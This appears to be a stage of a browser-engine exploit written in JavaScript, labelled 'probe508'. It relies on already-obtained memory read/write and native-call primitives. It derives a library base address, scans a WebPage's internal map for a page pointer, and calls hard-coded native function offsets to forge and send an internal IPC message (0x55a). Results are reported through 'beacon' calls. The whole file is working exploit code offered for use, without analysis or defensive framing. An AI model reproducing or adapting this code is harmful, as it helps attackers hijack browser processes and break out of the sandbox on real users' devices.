// probe508 — send 0x55a through the real MessageSender at WebPage+0x20.
// sender 0x7144d0(sender, &enc, options) => 0x70b210(conn,&enc,options,0).
// Trailing match index present first (no close); success => *(u64*)S == 0.
const MSG = 0x55a;
let S = 0, img = 0, bm = 0, enc = 0;
let base = 0n, WP = 0n, conn = 0n, pageID = 0n, pagePtr = 0n;
function recon() {
  try {
    const t = native_context.targets;
    base = BigInt.asUintN(64, BigInt(t.ap)) - 0x3145ab0n;
    WP = BigInt.asUintN(64, read64(Number(base + 0x336e268n)));
    conn = BigInt.asUintN(64, read64(Number(WP + 0x20n)));
    const map = BigInt.asUintN(64, read64(Number(WP + 0x78n)));
    let mask = 0;
    try { mask = Number(BigInt.asUintN(32, read64(Number(map - 8n)))) & 0xffff; } catch (e) {}
    const pvt = base + 0x31bc320n, svt = base + 0x31bc398n;
    for (let i = 0; i <= mask && i < 0x400 && pageID === 0n; i++) {
      try {
        const key = BigInt.asUintN(64, read64(Number(map + BigInt(i * 16))));
        if (key === 0n || key === 0xffffffffffffffffn) continue;
        const val = BigInt.asUintN(64, read64(Number(map + BigInt(i * 16 + 8))));
        if (val < 0x1000n) continue;
        if (BigInt.asUintN(64, read64(Number(val))) === pvt) {
          const sv = BigInt.asUintN(64, read64(Number(val + 0x20n)));
          if (sv === svt) { pageID = key; pagePtr = val; }
        }
      } catch (e) {}
    }
  } catch (e) { beacon('P508RERR', String(e)); }
}
function poc_prepare() {
  recon();
  S = malloc(8); write64(S, 0n);
  img = malloc(0x20); for (let i = 0; i < 0x20; i++) write8(img + i, 0);
  bm = malloc(0x20); for (let i = 0; i < 0x20; i++) write8(bm + i, 0);
  write32(bm + 0, 1); write32(bm + 4, 1); write8(bm + 9, 0); write8(bm + 0xa, 0);
  write32(bm + 0xc, 0); write32(bm + 0x10, 4); write32(bm + 0x14, 0); write32(bm + 0x18, 3);
  globalThis.POC_ROUNDS = 4;
  globalThis.PROBE_OUTPUTS = [];
  beacon('P508R', `base=0x${base.toString(16)}|pageID=0x${pageID.toString(16)}|page=0x${pagePtr.toString(16)}|conn=0x${conn.toString(16)}`);
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  if (R === 0) return [{ address: Number(base) + 0x325e70, args: [0x240, 0, 0, 0, 0, 0], tag: 'malloc' }, ER];
  if (R === 1) {
    if (pageID === 0n || enc < 0x1000) { beacon('P508NO', `enc=0x${enc.toString(16)}|pageID=0x${pageID.toString(16)}`); return [ER]; }
    return [
      { address: Number(base) + 0x710dc0, args: [enc, MSG, Number(pageID), 0, 0, 0], tag: 'ctor' },
      { address: Number(base) + 0x5a53b0, args: [enc, img, 0, 0, 0, 0], tag: 'img' },
      { address: Number(base) + 0x583730, args: [enc, bm, 0, 0, 0, 0], tag: 'bm' },
      { address: Number(base) + 0x711420, args: [enc, 4, 4, 0, 0, 0], tag: 'idx' },
      ER];
  }
  if (R === 2) {
    if (pagePtr < 0x1000n) { beacon('P508NOP', `page=0x${pagePtr.toString(16)}`); return [ER]; }
    return [{ address: Number(base) + 0x7144d0, args: [Number(pagePtr) + 0x20, S, 0, 0, 0, 0], tag: 'send' }, ER];
  }
  return [ER];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { enc = n(v[1]); if (enc > 0) write64(S, BigInt(enc)); beacon('P508M', `enc=0x${enc.toString(16)}`); return false; }
  if (R === 1) { beacon('P508A', `ctor=${n(v[1])}|img=${n(v[2])}|bm=${n(v[3])}|idx=${n(v[4])}`); return false; }
  if (R === 2) { beacon('P508B', `send=${n(v[1])}`); return false; }
  if (R === 3) { let a = -1n; try { a = BigInt.asUintN(64, read64(S)); } catch (e) {} beacon('P508', `Sstar=0x${a.toString(16)}|pageID=0x${pageID.toString(16)}`); return false; }
  return false;
}
function poc_finish() {}
